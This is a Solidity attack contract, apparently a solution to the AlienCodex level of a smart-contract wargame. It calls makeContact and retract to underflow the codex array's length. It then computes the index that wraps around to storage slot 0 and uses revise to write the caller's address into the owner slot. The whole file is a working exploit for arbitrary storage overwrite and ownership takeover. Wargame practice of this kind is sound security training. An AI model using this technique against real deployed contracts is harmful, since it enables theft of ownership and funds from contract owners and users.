// SPDX-License-Identifier: MIT
pragma solidity ^0.5.0;

import {AlienCodex} from "z_levels/AlienCodex.sol";

contract AlienCOdexHAck{
    AlienCodex ac ;

    constructor(address _target) public{
        ac = AlienCodex(_target);
    }

    function attack() external{

        ac.makeContact();
        ac.retract();
        uint256 codexZeroIndex = uint256(keccak256(abi.encode(1)));
        uint256 MAX_UINT256 = 2**256 - 1;
        uint256 targetIndex = MAX_UINT256 - codexZeroIndex + 1;

        ac.revise(targetIndex, bytes32(uint256(uint160(tx.origin))));   
    }
}